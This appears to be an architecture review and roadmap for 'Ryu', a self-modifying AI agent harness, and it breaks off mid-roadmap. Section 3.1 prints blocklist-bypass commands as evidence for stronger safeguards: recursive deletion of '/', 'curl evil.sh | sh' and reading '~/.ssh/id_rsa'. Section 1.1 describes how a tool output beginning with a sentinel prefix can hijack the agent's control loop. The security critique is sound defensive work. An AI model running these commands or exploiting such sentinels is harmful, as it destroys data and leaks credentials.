# Ryu: Architecture Review, Competitive Analysis, and Differentiation Roadmap

**Reviewed version:** v275 (318 commits, `57edd19`)
**Review date:** 2026-08-14
**Method:** Direct source ingestion, full test-suite execution, static measurement. No claims below rest on README assertions alone unless flagged.

---

## Executive Summary

Ryu is a ~32k-line Python agent harness (16.4k LOC `ryu_ai/`, 5.9k LOC `tui.py`, 9.6k LOC tests) that has been substantially built by itself. It exposes 48 tools across 6 LLM backends, a Textual TUI with an embedded editor, hierarchical tasks, a salience-scored persistent memory store, recursive multi-agent orchestration, and an autonomous driver mode. 713 tests collect; **all pass** (verified, ~excluding the known-flaky `test_tui_process_message.py`, which also passes but is load-sensitive).

**The honest one-line verdict:** Ryu's *context engineering* and *orchestration* layers are genuinely ahead of most open-source competitors and in places ahead of Claude Code. Its *ecosystem and integration* layers are far behind — and after the repositioning in §6, **most of that gap is now deliberate.**

**Positioning (decided in §6, post-v282):** Ryu is a **hacker power tool, not an org platform.** It optimizes autonomous work per dollar and per operator-hour for *one person on hardware they control*. The org-shaped roadmap items — MCP server, RBAC, OTel export, shared memory, SSO — are **explicitly rejected**, not deferred. See §6.1 for the cuts and the honest cost of each.

**What is actually differentiated (verified, not aspirational):**

| Capability | Evidence | Competitive position |
|---|---|---|
| Cache-aware eviction (`_select_oldest_contiguous`) | `context.py:396-471` | **Ahead of everyone.** Evicts the oldest *contiguous prefix* to move the cache breakpoint once, rather than fragmenting the prefix. No competitor does this. |
| Effort-scoped file pinning | `context.py:126-254` | **Unique.** Agent declares a unit of work; files read during it are auto-pinned and immune to eviction until the effort closes. |
| Salience-weighted memory with kind taxonomy | `memory.py:61-88, 297-311, 529-628` | **Ahead of Claude Code's `CLAUDE.md`.** Token-budgeted injection (700 tok default), exponential recency decay, kind-weights favoring decisions/pitfalls/conventions. |
| Self-modification guardrail (`finish`) | `tools.py:1623-1660` | **Unique.** Refuses to commit unless ruff + import smoke + a 7-scenario tool-loop eval all pass. This is the mechanism that makes self-hosting safe. |
| Backend breadth incl. Claude Pro/Max OAuth reuse | `backends.py`, `claude_code_auth.py` | **Ahead.** 6 backends; reuses the Claude Code CLI's own credentials. |

**Status of the original blockers (this review drove the fixes):**

| # | Blocker as first written | Status |
|---|---|---|
| 1 | No per-tool-call approval gate; `exec_tool` unconditional; 17-entry regex blocklist defaulting to `warn` | **FIXED (v276).** Capability model over all 48 tools; `yolo`/`gated`/`plan` modes; single choke point at `ToolExecutor.exec_tool`; no tool can un-gate the agent. |
| 2 | No sandboxing | **FIXED (v278–282).** Write jail (symlink-escape-proof), secret-path read denial, bwrap/seatbelt bash wrapping, opt-in Docker. |
| 3 | No MCP | **REJECTED, not deferred.** Org-shaped integration surface; `plugins.py` is strictly more capable for a solo operator. Cost of this cut stated plainly in §6.1. |
| 4 | No headless/CI mode with structured output | **RESCOPED → H4.** Not "CI mode" but *UNIX composability*: stdin/stdout, pipes, hooks, `xargs`. CI is a side effect. |
| 5 | No benchmark numbers | **RESCOPED → H7.** Self-instrumentation for the operator (work-per-dollar, eviction A/B) over marketing benchmarks. |

**The blocker that replaced them — and it is worse than any of the above:**

**The zero-cost differentiator is built but disconnected.** `freebie` (1,596 LOC) ranks free models and `FreebieClient` implements a complete failover waterfall — and neither is reachable from the agent loop. `free_auto_failover` is a **dead flag**: written by `/free auto on`, asserted by tests, **read by nothing**. The tests certify state mutation, not effect. The single most defensible capability in the project does not run. See §6 H1.

---

## 1. Architecture Deep-Dive

### 1.1 The core loop

`Ryu.send_user_message` (`core.py:2471-2655`) is a single flat `while True` — deliberately not a graph. One iteration:

```
append user turn
  → auto_evict(messages)            # cache-aware, may rewrite history
  → _sanitize_tool_pairs(messages)  # UNCONDITIONAL invariant enforcement
  → api.send_message(messages, system=_build_system_blocks())
  → loop:
      append assistant turn
      collect tool_use blocks; break if none
      break if stop_reason ∈ {end_turn, stop_sequence}   # strip orphan tool_use
      for each tool_use:
          exec_tool → interpret_tool_result → ToolSignal
          dispatch on signal.action ∈ {CLEAR_CONTEXT, FOCUS_TASK, FINISH, COMPACT, TASK_DONE, NORMAL}
      append tool_results as one user turn
      auto_evict + sanitize + resend
```

**The load-bearing design decision is the `ToolSignal` sentinel channel** (`core.py:50-101`). Tools return strings; certain prefixes (`__COMPACT__:`, `__CLEAR_CONTEXT__`, `__FOCUS_TASK__:`, `__FINISH__:`) are parsed by `interpret_tool_result` into control-flow actions. This lets a *tool* mutate the *loop that is executing it* — the primitive that makes `compact`, `clear_context`, `focus_task`, and `finish` possible without a separate control plane.

**Critique:** this is a string-typed control channel. `test_tool_signals.py` correctly tests that bare sentinels require exact match and that payloads containing colons survive. But it remains true that any tool whose *legitimate output* begins with `__FINISH__:` would terminate the turn. Reading a file containing that literal is enough. Low probability, unbounded blast radius. A structured return type (`ToolResult(body, action)`) would cost one refactor and close it permanently.

**The `_sanitize_tool_pairs` unconditional call is the single best line in the codebase.** The comment at `core.py:2476-2481` documents exactly why: eviction only sanitizes when it evicts, so a turn orphaned by an exception, rollback, retry, or crashover would otherwise reach the API and trigger a 400. Most harnesses learn this lesson the hard way and patch it at the eviction site only. Ryu enforces it at the send site — the correct place.

### 1.2 Context model — the strongest subsystem

`ContextManager` (`context.py`, 881 LOC) indexes the message list into `ConversationTurn`s, where a turn = one user text message plus everything until the next user text message. Each turn is scored (`score_turn`, L335-375):

```
score = base(category) + 0.30·exp(-4·(1-position)) - min(0.10, tokens/50000)

base:  compaction 0.90 │ planning 0.75 │ config 0.70 │ instruction 0.60
       tool_chain 0.40 │ file_read 0.25 │ error 0.15

hard-protected (score = 1.0): turn 0, last PROTECTED_TAIL turns,
                              already-evicted turns, effort-pinned turns
```

Three things here are better than the field:

**(a) Exponential recency, not a cliff.** The comment (L362-366) explains the intent: a smooth gradient so turns just before the protected tail aren't dropped as readily as mid-conversation turns. Most harnesses use a hard window boundary.

**(b) Cache-aware eviction policy.** `auto_evict` (L396-440) deliberately triggers *late* — only near the hard ceiling or within one compaction budget of it — and then frees a *large contiguous oldest prefix* in one shot, and refuses to act at all if it can't free `AUTO_EVICT_MIN_FREE`. The rationale is explicit: eviction busts the provider prompt cache from the first rewritten turn onward, so you want that to happen rarely and to move the breakpoint cleanly forward rather than fragmenting the prefix. **This is a genuinely sophisticated insight that I have not seen implemented elsewhere.** Naive scattered eviction re-invalidates the cache on every turn; the cost difference on a long session is large.

**(c) Effort blocks.** `begin_effort` / `complete_effort` (L126-254) let the agent open a named scope, auto-pin every file read while it's open, and evict exactly that scoped context on close — *unless* another open effort needs the file or it's in the protected tail. This is a declarative, agent-driven working-set that no competitor offers.

Verified empirically per project memory (`cache_strategy_verified_v226`): system blocks are stable across turns and cache breakpoints land correctly.

**Measured overhead [CORRECTED v283, real tokenizer]:** the 48 tool schemas sum to **7,570 tiktoken tokens** (raw `tools.json` incl. whitespace = 9,107; minified = 6,487). **An earlier draft of this review published 9,855 from a chars/4 estimate — a 23–34% overstatement, now retracted.** Plus `system_prompt.txt` ≈ 2,424 (also chars/4, likewise suspect). Floor ≈ **10,000 tokens, ~5.6% of the 180k budget** before a single user message.

The floor grows with every tool added and nothing resists it. But the cost is **not** what it appears: schemas sit in the cached prefix (`backends.py:1347-1354`), so on a caching backend they bill at $0.30/Mtok — **~$0.23 per 100 turns, which is noise.** The real costs are (a) uncached backends, i.e. exactly the free/local tier H1 targets, where the same block bills 10× more, and (b) decision-surface dilution on weak models. See `tool-audit.md` for the full measurement and Roadmap H2.

### 1.3 Tool registration

Three-source registry:
1. **`tools.json`** — 48 declarative schemas.
2. **`ToolExecutor._handlers`** — a name→callable dict (`tools.py:79-122`).
3. **`plugins.py`** — external modules exposing `tool_definition()` + `handle()`.

`test_tool_registry.py` enforces the bijection in both directions: every `tools.json` entry has a handler, and no handler is orphaned. This is the right invariant and it is tested — a small thing that prevents a whole class of silent breakage.

The plugin contract (`plugins.py:1-45`) is well-designed on three points, each documented with its rationale: plugins **cannot shadow built-ins** (shadowing `bash` or `save` would be an invisible code-execution footgun); a broken plugin **degrades rather than crashes** (import errors become diagnostics, agent still starts); handlers are **wrapped** so exceptions become normal `Error:` tool results the model can read and react to.

**Critique:** it's a *Python-import* plugin API, not a *process/protocol* API. A plugin runs in-process with full agent privileges. There is no manifest, no capability declaration, no versioning, no distribution story. It is strictly less useful than MCP and mutually incompatible with it.

### 1.4 Self-hosting bootstrap

The chicken-and-egg is resolved by `finish` (`tools.py:1623-1660`), which detects whether cwd is the Ryu repo itself (`cwd.is_relative_to(repo_dir)`) and, if so, gates the commit behind three checks **in order**, aborting on the first failure:

```
ruff check .                        → abort on nonzero
python -c "import ryu_ai; import tui" → abort on nonzero   (smoke)
_run_eval_guard()                    → abort on failure    (7 tool-loop scenarios)
_tag_pre_upgrade(repo_dir)           → rollback point
_git_save(...)                       → VERSION bump + commit
pip install -e .                     → reinstall
```

The eval guard (`tests/eval/test_loop_evals.py`) replays scripted `tool_use` sequences through the **real** `Ryu.send_user_message` with a fake backend. So the agent cannot ship a change that breaks the loop it is running on — it will refuse to commit. **This is the correct answer to "how do you let an agent modify its own harness," and it is the most defensible design decision in the project.**

**Where it leaks:** `pip install -e .` happens *after* the commit. A change that passes lint+smoke+eval but breaks at runtime is committed and installed before anyone finds out. The pre-upgrade tag makes recovery possible but not automatic. There is no post-install verification and no automatic rollback.

Measured self-modification cadence: 278 versioned commits, **avg 8.7 files changed per commit** over the last 30. That is large-grained, agent-scale commits, not human-scale ones.

### 1.5 Orchestration

`AgentOrchestrator` (`agents.py`, 1003 LOC): two tiers (worker / leader), `max_depth=3`, parallel dispatch via threads. Workers get a restricted toolset; leaders additionally get tasks/memory/checkpoint/apply_patch (`LEADER_EXTRA_TOOLS`, L104-118) but are still denied `get_user_input`, `upgrade`, `finish`, `set_system` — human-only and process-restarting tools. The tier boundary is drawn thoughtfully.

Two coordination primitives that competitors lack:
- **`AdvisoryBoard`** — a token-bounded ring buffer of expiring advisories so peers don't misread churn (rebuilds, mass edits) as breakage.
- **`FileClaimRegistry`** (L262-299) — advisory write-claim tracking. It deliberately **does not block** (agents legitimately touch shared files sequentially); it *detects* an overlapping claim by a concurrently-running peer and injects a loud warning into the tool result.

**Critique:** advisory-only conflict detection means parallel subagents editing the same file still last-write-win. The warning arrives in the tool result, i.e. *after* the write. The real fix is git worktree isolation per agent (Roadmap H5). Also: `agent_dispatch` blocks until all complete, so a single slow agent stalls the batch; only `drive_start` is truly async.

### 1.6 Dependency graph

```
config ─────────────────┬──────────────────────────────┐
  │                     │                              │
  ├→ backends ──→ context ──┐                          │
  │      │                  │                          │
  │      └──────────────────┼→ core.Ryu ←──────────────┤
  │                         │    ▲   ▲                 │
memory, metadata, tasks ────┘    │   │                 │
sessions, conversations, trace ──┘   │                 │
                                     │                 │
  tools.ToolExecutor ────────────────┘                 │
     │  └→ plugins                                     │
  agents.AgentOrchestrator ──→ autodrive               │
     └→ agent_templates                                │
                                                       │
  commands (declarative table) ──→ core handlers ──────┘
  tui.py ──→ core.Ryu (composition, not inheritance)
```

Clean layering with **one wart**: `tools.py` holds `from .core import Ryu` under `TYPE_CHECKING` and `core.py` constructs `ToolExecutor` — a deliberate circular dependency broken only by the type-checking guard. It works, but `core.py` at 2,847 lines and `tools.py` at 2,069 are both past the point where they should be packages.

---

## 2. Capabilities Taxonomy

### (a) Demonstrated in-distro — verified by reading code and running tests

| Capability | Evidence | Failure modes observed |
|---|---|---|
| 48-tool agentic loop | `tools.json` + registry bijection test | Sentinel-prefix collision (§1.1) |
| 6 LLM backends | `backends.py` 1,897 LOC, `test_backends.py` | OpenRouter ctor mutates process-global `MODEL_ALIASES` (recorded pitfall) |
| Streaming (Anthropic-family) | `backends.py`, `test_streaming.py` 342 LOC | Tool blocks taken from final message to preserve pairing — correct |
| Cache-aware eviction | `context.py:396-471`, `test_context.py` 552 LOC | Under-count on non-tiktoken backends → real overflow |
| Effort-scoped pinning | `context.py:126-254` | Unclosed effort pins forever; no timeout |
| Salience memory | `memory.py` 633 LOC, `test_memory_v2.py` | Budget (700 tok) silently drops entries |
| Hierarchical tasks | `tasks.py`, YAML under `.ryu/tasks/` | `recover_task_yaml` exists → corruption has happened |
| Multi-agent, depth 3, parallel | `agents.py`, `test_agents.py` 409 LOC | Advisory-only file conflicts; blocking dispatch |
| Auto-drive | `autodrive.py`, `test_autodrive.py` | Round cap only termination guarantee |
| Self-modification with eval gate | `tools.py:1623-1660`, `tests/eval/` | Post-install breakage uncaught |
| TUI + tabbed editor | `tui.py` 5,867 LOC, 4 TUI test files | Textual markup injection (fixed, regression-tested) |
| JSONL tracing, `/stats`, `/trace` | `trace.py` 153 LOC | Local only; no export |
| Plugin API | `plugins.py`, `test_plugins.py` 285 LOC | In-process, full privilege |
| Setup wizard | `setup_wizard.py`, 12 tests | — |

### (b) Architecturally plausible extensions

MCP client (plugin layer is the natural seam); approval gate (single choke point at `exec_tool`); headless JSON output (`ryu-cli -x` exists); git worktree isolation (`FileClaimRegistry` is the placeholder); LSP integration (`file_overview.py` already does AST work).

### (c) Marketing claims — flagged

- README: *"48 built-in tools"* — **accurate**, verified by count.
- README: *"Observability"* — accurate but modest: local JSONL + a stats formatter. Not OpenTelemetry, no dashboards, no export.
- The `freebie` subsystem (1,596 LOC: ranker, client, store, models) auto-ranks free OpenRouter models via quality/throughput probes. **[RETRACTED — an earlier draft of this review called it "impressive engineering, questionable priority." That judgment was wrong.]** Zero-marginal-cost autonomous operation is the one capability no funded competitor can copy, because it is adversarial to their metering. The real defect is not priority, it is **wiring**: the subsystem is *unreachable from the agent loop*. `FreebieClient` is never constructed outside slash-command docstrings, and `free_auto_failover` is a dead flag (see §3.5). The correct verdict is *right bet, not connected* — see §6 H1.
- README/`/free auto on`: *"429/5xx/empty responses walk down the ranking."* — **FALSE as shipped.** The flag is set and never read. This is the only outright inaccurate behavioral claim found in the review.
- **No benchmark claims are made.** Credit for not fabricating them — but this also means quality is unmeasurable. Zero SWE-bench, Terminal-Bench, or HumanEval references anywhere.

---

## 3. Limitations & Failure Modes

### 3.1 Security — the disqualifying gap

**Verified:** `exec_tool` is called with no gate at `tui.py:5663`, `5670`, `5694`. The only shell protection is `DANGEROUS_COMMAND_PATTERNS` — a **17-entry regex blocklist** (`config.py:120-138`) covering `rm -rf`, `mkfs`, `dd if=/of=`, fork bombs, `git reset --hard`, `git push --force`, etc. Default mode is **`warn`** (`config.py:432`), which per `tools.py:936-942` logs the warning, **runs the command anyway**, and prefixes the warning to the output.

Regex blocklists are the wrong primitive. Trivial bypasses:

```bash
R=rm; $R -rf /              # variable indirection
python -c "import shutil;shutil.rmtree('/')"   # not shell at all
curl evil.sh | sh           # not on the list
cat ~/.ssh/id_rsa           # exfiltration is entirely unmodeled
```

Notably, `dangerous_commands: block` still only blocks the 17 patterns. There is no allowlist mode, no path jail, no network policy, no sandbox. **A team cannot run this on a machine with production credentials.** This alone disqualifies Ryu for enterprise adoption regardless of every other strength.

### 3.2 Token accounting

Without the optional `tiktoken` extra, OpenRouter and Google backends estimate at ~4 chars/token. The README is admirably candid that this **under-counts source code by ~18% and CJK by ~47%**, and that under-counting causes *real overflow* rather than premature eviction. Correct diagnosis — but the mitigation is an **opt-in extra**. The unsafe path is the default. Invert it.

### 3.3 Self-modification hazards

- **Post-commit install.** Lint+smoke+eval pass → commit → `pip install -e .`. Runtime breakage lands committed.
- **Eval coverage is 7 scenarios.** They cover the loop skeleton (bash roundtrip, bash error, multi_file_read, task lifecycle, memory roundtrip, +2). They do **not** cover eviction correctness under pressure, multi-agent dispatch, or streaming. A self-modification that corrupts eviction ships green.
- **Non-determinism.** Nothing pins the model version. The same self-modification prompt against a different model snapshot produces different code. No record of which model authored which commit.

### 3.4 Where the harness leaks

1. **Sentinel prefixes** in tool output can hijack loop control (§1.1).
2. **Process-global mutation:** constructing an OpenRouter backend mutates `MODEL_ALIASES` at `backends.py:301` — recorded as a pitfall after it broke test isolation.
3. **`data_root` binds at `Config()` construction** (`Path.cwd() / ".ryu"`), so `chdir` alone does not isolate a test from the real store. This leaked the eval harness into the live `.ryu` store once (fixed v267).
4. **A wildcard `.gitignore`** written by `venv` into the project root silently swallowed 18 source files (recovered v269). The project doubles as its own virtualenv — a structural hazard, not a one-off.
5. **`test_tui_process_message.py` is flaky and load-sensitive** (~134s for 7 tests) — self-documented in project memory.

Items 2–4 are all instances of the same root cause: **the harness runs in the same process, same cwd, and same git tree as the thing it modifies.** That is what makes self-hosting cheap, and it is also what makes it leak.

### 3.5 Where the system lies to itself

- **`/stats` reports tool error rate** by prefix-matching `"Error"` on result strings. A tool that fails while returning a non-`Error`-prefixed string is counted as a success.
- **Context reports quote estimates as facts** on heuristic backends — an 18% under-count is presented with the same authority as a tiktoken number.
- **`finish` reports success on green lint+smoke+eval**, which is a *much* weaker claim than "this change is correct."
- **`/free auto on` reports a behavior that does not exist.** `free_auto_failover` (`config.py:388`) is written by `core.py:1377` and asserted by `test_slash_dispatch.py:153-157`, but `grep -rn free_auto_failover` finds **no reader in any send path**. The user is told failover is enabled; no failover code runs. Worse, the test suite *certifies the lie* — it asserts the flag flips, not that behavior changes. This is the highest-severity instance of the pattern in this section: the harness's tests confirm state mutation rather than effect.

---

## 4. Design Philosophy Critique

### The implicit bets

**Bet 1: Context engineering is the moat.** Ryu spends 881 LOC on `ContextManager` and 633 on `memory` — ~9% of non-TUI code on deciding what the model sees. **This bet is correct and is the project's strongest.** Competitors mostly do naive truncation or summarize-on-overflow. Ryu does categorized, recency-graded, cache-aware, agent-pinnable eviction. This is where the differentiation is real.

**Bet 2: Harness-first, model-agnostic.** 6 backends, no fine-tuning, no model-specific prompting beyond templates. **Defensible.** Model capability is rising; harness quality is the durable layer. The cost is a 1,897-line `backends.py` of adapter code and a lowest-common-denominator feature set (streaming only on Anthropic-family).

**Bet 3: Autonomy over steerability.** Auto-drive, agent dispatch, self-modification, originally no approval gates. **This was the wrong bet as an absolute, and it has now been corrected — in the right way.** R1/R2 (v276–282) added a capability model, `gated`/`plan` modes, and a sandbox, but kept **`yolo` as the default**. That is the correct resolution for a hacker power tool: steerability is *available and one flag away*, not mandatory. An org tool would invert that default; Ryu should not. The remaining unbuilt steerability — RBAC, policy-as-code, audit shipping — is org-shaped and explicitly rejected in §6.1.

**Bet 5 (implicit, and the most important one): zero marginal cost is a moat.** The `freebie` subsystem bets that a harness which runs free and local models well is more valuable than one that runs frontier models slightly better. **This bet is correct and radically under-executed.** It is the only capability in the project that a funded competitor is *structurally* barred from copying, because free-model routing is adversarial to metered revenue. The project built the machinery and never connected it to the loop (§6 H1). An earlier draft of this review misread this subsystem as a distraction; that was a failure to see the strategy, and it is retracted.

**Bet 4: Strings as the tool interface.** Every tool returns `str`; control flow rides on magic prefixes. **Cheap and wrong.** It bought fast iteration and costs type safety, structured errors, and streaming tool output.

### Competitive positioning

| | Ryu | Claude Code | Codex CLI | Cursor/Kilo | OpenHands | SWE-agent | LangGraph |
|---|---|---|---|---|---|---|---|
| Permission gate | ✅ **v276** (yolo default, gated/plan opt-in) | ✅ per-tool prompts | ✅ sandbox+approval | ✅ diff review | ✅ container | ⚠️ | N/A |
| Sandbox | ✅ **v278–282** (jail/bwrap/Docker) | ⚠️ opt-in | ✅ seatbelt/landlock | ⚠️ | ✅ Docker | ✅ Docker | N/A |
| MCP | ❌ *(rejected, §6.1)* | ✅ | ✅ | ✅ | ⚠️ | ❌ | ⚠️ |
| Headless/CI | ⚠️ `-x` only | ✅ `-p --output-format json` | ✅ | ⚠️ | ✅ | ✅ | ✅ |
| Context eviction | ✅ **best-in-class** | ⚠️ auto-compact | ⚠️ | ⚠️ | ⚠️ | ⚠️ | manual |
| Persistent memory | ✅ **salience-scored** | ⚠️ `CLAUDE.md` | ⚠️ | ⚠️ | ⚠️ | ❌ | manual |
| Multi-agent | ✅ depth-3 + drive | ✅ subagents | ⚠️ | ❌ | ✅ | ❌ | ✅ graphs |
| Self-modification | ✅ **eval-gated** | ❌ | ❌ | ❌ | ❌ | ❌ | ❌ |
| Benchmarks | ❌ none | ✅ | ✅ | ⚠️ | ✅ | ✅ | N/A |
| Backends | ✅ 6 | ❌ 1 | ⚠️ | ✅ | ✅ | ✅ | ✅ |
| IDE/LSP | ❌ | ⚠️ ext | ⚠️ | ✅ **native** | ⚠️ | ❌ | ❌ |
| Git worktree isolation | ❌ | ⚠️ | ⚠️ | ❌ | ✅ | ✅ | ❌ |

**Reading:** Ryu wins outright on context eviction, memory, eval-gated self-modification, and backend breadth. Permission gating and sandboxing moved from ❌ to ✅ in v276–282, closing the disqualifying gap for an individual operator.

**But the table itself encodes the wrong frame.** Every column in it is a *platform-team evaluation axis*. Scored on the axes that matter to the person actually typing, the picture inverts:

| | Ryu | Claude Code | Codex CLI | Cursor | OpenHands |
|---|---|---|---|---|---|
| Marginal cost of an overnight run | **$0 (once H1 lands)** | metered | metered | subscription | model cost |
| Runs on local models | ✅ ollama/lmstudio/vllm | ❌ | ❌ | ❌ | ✅ |
| Vendor can revoke your access | **no** | yes | yes | yes | partial |
| Free-tier failover routing | **unique (built, unwired)** | ❌ | ❌ | ❌ | ❌ |
| Context engineering per token | **best-in-class** | ⚠️ | ⚠️ | ⚠️ | ⚠️ |
| Agent modifies its own harness | **✅ eval-gated** | ❌ | ❌ | ❌ | ❌ |

**No funded competitor will ever fill row 1, 3, or 4** — free-model routing directly cannibalizes metered revenue. That is not a technical moat, it is an *incentive-incompatibility* moat, which is more durable. This is the frame §6 adopts.

---

## 5. Practical Utility Assessment

**Onboarding.** `ryu-setup` is genuinely good: picks a backend, prompts only for needed credentials, verifies with a one-token call. On `claude-code` there is nothing to enter — it reuses the Claude Code CLI's existing login. **Time-to-first-useful-agent: ~5 minutes** on the default backend. That is competitive with anything on the market.

**Debuggability.** Above average. JSONL traces, `/trace` wire-level envelope debugging, `/stats`, `/context`, `/cost`, a tool audit log. Below Claude Code on transcript inspection; above most OSS.

**Observability.** Local-only. No OTel, no export, no aggregation across sessions. Adequate for one developer, insufficient for a team.

**Extensibility.** Plugin API works and is well-guarded, but is in-process Python. The absence of MCP means the entire third-party tool ecosystem is unavailable and every integration must be written by hand.

**Production readiness: the question is now mis-posed.** As of v276–282 the original disqualifier is gone — an operator can run `--gated` with a filesystem jail and bwrap confinement. What remains missing (RBAC, audit export, shared policy) is org-shaped and **deliberately out of scope** (§6.1). The honest formulation:

- **Ready as a personal power tool on a machine you control:** yes, today. 732 passing tests, ruff+mypy in CI on 3.10/3.12, disciplined pitfall documentation, a real regression eval harness, and now a permission + sandbox layer.
- **Ready as fleet-deployed org infrastructure:** no, and it is not trying to be. Anyone needing that should adopt OpenHands or Claude Code Enterprise.

**Note the default:** `yolo` remains the default mode. That is the right call for the target user and the wrong call for anyone else — which is precisely the positioning statement, expressed as a config value.

**Maintenance burden of a self-modifying harness.** Lower than expected, for a specific reason: the `finish` gate means the agent's changes are *mechanically* validated before they land. The real burden is elsewhere — 8.7 files/commit means large diffs, and `core.py` (2,847 LOC) plus `tui.py` (5,867 LOC) are approaching the size where an agent's own context management starts to strain on them.

**Who should adopt today:** solo developers, researchers, and hobbyists who want (a) best-in-class context management, (b) recursive multi-agent orchestration, and (c) — once H1 lands — **autonomous overnight runs at zero marginal cost on free or local models.** The last item is the reason to choose Ryu over anything else, and it is the reason to treat H1 as the top of the roadmap.

**Who should not:** anyone with compliance requirements, shared infrastructure, or a platform team that must certify the tool. Not because Ryu is unsafe on a personal box — it no longer is — but because the roadmap has explicitly declined to build what those buyers need. Choosing Ryu means choosing the operator's interests over the organization's.

**Time-to-first-useful-agent: ~5 minutes** on the default backend (`ryu-setup` reuses Claude Code CLI credentials, nothing to enter). On the free-model path, add a multi-minute `/free refresh` probe run — which H1 moves to the background so it stops blocking the UI.

---

## 6. Roadmap — Hacker Power Tool, Not Org Platform

**This roadmap was rewritten after R1 (permissions) and R2 (sandbox) shipped (v276–v282).** The original sequencing optimized for *enterprise adoption-blocking severity*. That was the wrong objective function for this project, and the rest of this section explains why and replaces it.

### 6.0 The positioning decision

There are two coherent products in this codebase and they pull in opposite directions:

| | **Org tool** | **Hacker power tool** |
|---|---|---|
| Buyer | Platform/security team | The person typing |
| Wins on | Compliance, audit, SSO, integration surface | Leverage per token, per dollar, per hour |
| Needs | MCP, OTel, RBAC, shared memory, SOC2 story | Zero marginal cost, scriptability, no gatekeeper |
| Failure mode | Feature checklist with no user | Powerful tool nobody can trust with prod creds |
| Ryu's current fit | Structurally poor | **Structurally excellent** |

**The decision: build the hacker power tool.** The argument is not preference, it is fit:

1. **The differentiated assets serve the individual, not the org.** Cache-aware eviction, effort-scoped pinning, salience memory, and eval-gated self-modification all optimize *one operator's* cost and throughput on a long session. None of them is a procurement checkbox. An org buyer does not know what contiguous-prefix eviction is and will not pay for it.
2. **The org axes are a frontal war against funded incumbents.** RBAC, OTel, shared memory, and SSO are where Anthropic, Cursor, and OpenHands have staff and distribution. Ryu has one self-modifying agent. Competing there means losing slowly on someone else's terms.
3. **R1+R2 already bought the only safety that matters here.** The disqualifying gap in §3.1 was "cannot be trusted with a shell." Permissions (capability model, `gated`/`plan` modes, single choke point) and sandbox (write jail, bwrap/seatbelt, Docker) closed it *for an individual operator*. What remains unbuilt — RBAC, audit export, shared policy — is exactly the org-only residue. That work is now explicitly out of scope.
4. **`freebie` is not a distraction. It is the thesis.** The prior draft of this review called the 1,596-LOC free-model subsystem "impressive engineering, questionable priority." **That judgment was wrong and is retracted in §2c.** A harness that runs a full 48-tool agentic loop at **$0 marginal cost** is a category that no funded competitor will ever build, because it is directly adversarial to their revenue. Claude Code will not route you to a free model. Cursor will not. This is the single most defensible position available to this project, and it was already 90% built and left disconnected.

### 6.1 Explicitly rejected (do not build)

Naming what is cut is as load-bearing as naming what is built.

**REJECTED — R3: MCP client + server.** The prior draft called this "the strategic move." Retracted.
- *Server side* was a distribution play: expose Ryu's primitives so Cursor/Claude Code users consume them. That is a platform strategy that makes Ryu a dependency of its competitors and earns zero leverage for the person actually running Ryu.
- *Client side* has real value — third-party tool ecosystem — but `plugins.py` already loads arbitrary in-process Python tools, which is **strictly more capable** than MCP for a solo operator: no subprocess, no JSON-RPC hop, no schema round-trip, full access to the harness. MCP's advantages (process isolation, language independence, vendor-neutral distribution) are org-shaped advantages.
- **The honest cost of this cut:** every third-party MCP server (Playwright, Sentry, Postgres, Linear, ~1000s more) must be hand-written as a plugin instead of configured in one line. That is a genuine loss and the strongest argument against this decision. **[Position]** It is still correct to cut, because MCP schemas would land directly on the token floor that H2 exists to shrink — a dozen MCP servers is 10–30k tokens of schema before work starts, which on a free model is most of the usable window. If demand proves this wrong, the mitigation is narrow: a *thin, lazy* MCP client behind H2's progressive disclosure, never a server.

**REJECTED — R10: Team layer.** Shared memory backend, OTel export, per-user cost attribution, RBAC. Every item is org-shaped by construction. Local JSONL traces and `/cost` are sufficient for one operator. Cut entirely.

**Also rejected:** SSO/identity, policy-as-code, audit-log shipping, hosted control plane, "enterprise readiness" as a goal. Ryu should be *safe to run on your own machine*, which R1+R2 achieved. It should not attempt to be *certifiable on someone else's fleet*.

### 6.2 The new objective function

> **Maximize useful autonomous work per dollar and per operator-hour, on hardware the operator controls, with no vendor able to revoke it.**

Every item below is justified against that sentence or it is not in the roadmap.

---

### Phase 1 — Leverage (ship first; each is a direct multiplier on operator output)

**H1. Free-tier & local-model autonomy — the $0 agent.** *Highest priority. This is the differentiator, and it is currently broken.*

- **Verified defect:** `free_auto_failover` is a **dead flag**. It is defined at `config.py:388`, toggled by `/free auto on` at `core.py:1377`, and asserted by `test_slash_dispatch.py:153-157` — and **read by nothing in any send path**. `grep -rn free_auto_failover` returns only those four sites. The user turns on failover, the tests go green, and the behavior does not exist. This is the sharpest instance in the codebase of §3.5's "where the system lies to itself," and it is lying about the project's best feature.
- `FreebieClient` (`freebie/client.py`, 418 LOC) already implements the full waterfall: ranked traversal, 429/5xx/timeout detection (`_TRANSIENT_HTTP = {429,500,502,503,504}`), session blacklisting, tool-schema passthrough, streaming. It is **never constructed outside slash commands** — `grep -n FreebieClient` finds only docstrings in `commands.py` and `core.py`. The engine is built and not connected to the drivetrain.
- **Ship:** wire `FreebieClient` into the backend send path behind the flag; on transient failure walk the ranking instead of failing the turn; blacklist and continue. The payoff is stated correctly in the existing docstring at `core.py:1362` — *"the difference between a free-tier overnight drive finishing and dying at 3am."* Make that true.
- **Extend the waterfall to local models.** `providers.py` already declares `ollama`/`lmstudio`/`vllm`. A local model has no rate limit and no cost — it belongs at the *bottom* of the waterfall as the always-available floor, not as a separate backend the user must switch to by hand. Cloud free tier → next free model → local. A drive should never stop because a vendor throttled you.
- **Non-blocking `/free refresh`.** Ranking is a multi-minute probe run (`_PROBE_TIMEOUT=15s`, concurrency 8, comment in `ranker.py` explicitly cites TUI hangs). Run it as a background drive unit with progress, never on the UI thread.
- **Measured context reality (corrects the prior draft's assumption):** the live ranked store holds 5 free models, **all tool-capable, all ≥256k context** (median 262,144; max 1,000,000; composite scores 4.17–7.61/10). The free tier is **not** context-constrained today — it is *quality*- and *rate-limit*-constrained. Design H1 for throttling and quality fallback, not for tiny windows. **[Note: n=5 on one machine at one time; re-measure before relying on it.]**
- **DoD:** an overnight autonomous drive completes on free models with zero API spend, surviving at least one 429 storm; local model serves as terminal fallback; a test proves the flag actually changes send-path behavior (the regression that should have existed).

**H2. Shrink the resident tool surface — lazy schemas, resident index.** *Re-scoped by `tool-audit.md` (v283), which measured every tool call Ryu has ever made (4,335 entries, 114 days). The original framing — "7,773 tokens is 5.7% of budget, cut it" — was **wrong on the number and wrong on the reason**.*

- **Corrected measurement:** 48 schemas = **7,570 tiktoken tokens**, not the 9,855 chars/4 estimate published earlier in this review.
